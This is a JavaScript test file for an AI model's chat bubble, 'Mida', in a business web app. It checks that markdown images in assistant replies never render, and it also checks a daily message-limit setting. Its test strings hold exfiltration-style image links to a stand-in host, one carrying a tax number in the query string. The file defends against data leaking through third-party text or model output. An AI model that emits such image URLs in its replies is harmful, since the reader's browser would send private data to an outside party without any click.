// LF-100651 — a bolha da Mida nunca desenha um <img>.
//
// A resposta da Mida leva texto de terceiros (um nome de lead do formulário
// público, notas de processos) e texto do modelo. Um `![x](https://fora/…)`
// nesse texto fazia o browser de quem lê pedir o URL sem clique nenhum. Fica o
// texto alternativo, nenhuma imagem, nem a de um caminho do próprio site.
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { loadComponent, renderPage, plain } from './renderPage.mjs';

const MidaMessage = await loadComponent('Components/Mida/MidaMessage.jsx');

test('assistant markdown with external, data-carrying and same-origin images renders no <img>', () => {
    const html = renderPage(MidaMessage, {
        role: 'assistant',
        content: [
            '| Lead | Estado |',
            '|---|---|',
            '| ![Ana](https://attacker.invalid/p.png) | novo |',
            '',
            'Resumo ![dados](https://attacker.invalid/x?nif=123456789) e ![](//attacker.invalid/y.gif).',
            '',
            '![logo](/images/logo.png)',
            '',
            '[Abrir processo](/processos/detalhe/1)',
        ].join('\n'),
    });
    assert.doesNotMatch(html, /<img/i, 'nenhuma imagem pode sair na bolha da Mida');
    assert.doesNotMatch(html, /attacker\.invalid/, 'o URL da imagem não pode chegar ao HTML');
    // O texto alternativo fica, e o resto do markdown continua a funcionar.
    assert.match(plain(html), /Ana/);
    assert.match(plain(html), /dados/);
    assert.match(html, /<table/);
    assert.match(html, /href="\/processos\/detalhe\/1"/);
});

test('a user turn stays plain text', () => {
    const html = renderPage(MidaMessage, { role: 'user', content: '![x](https://attacker.invalid/p.png)' });
    assert.doesNotMatch(html, /<img/i);
    assert.match(html, /!\[x\]\(https:\/\/attacker\.invalid\/p\.png\)/);
});

// O limite diário de mensagens (o outro lado do mesmo cartão) aparece nas
// Definições Gerais com o valor em vigor, e só quando o servidor o manda.
test('general settings shows the Mida daily message limit with the current value', async () => {
    const { loadPage } = await import('./renderPage.mjs');
    const GeneralSettings = await loadPage('Admin/GeneralSettings.jsx');
    const props = { auth: { user: { id: 1, name: 'CEO', roles: ['CEO'] } }, settings: {}, roles: [] };
    const html = renderPage(GeneralSettings, { ...props, midaDailyLimit: { current: 120, default: 750, max: 100000 } });
    assert.match(plain(html), /Limite diário de mensagens da Mida/);
    assert.match(html, /<input[^>]*name="mida_daily_message_limit"[^>]*value="120"/);
    assert.match(plain(html), /0 = sem limite/);
    assert.doesNotMatch(renderPage(GeneralSettings, props), /mida_daily_message_limit/);
});
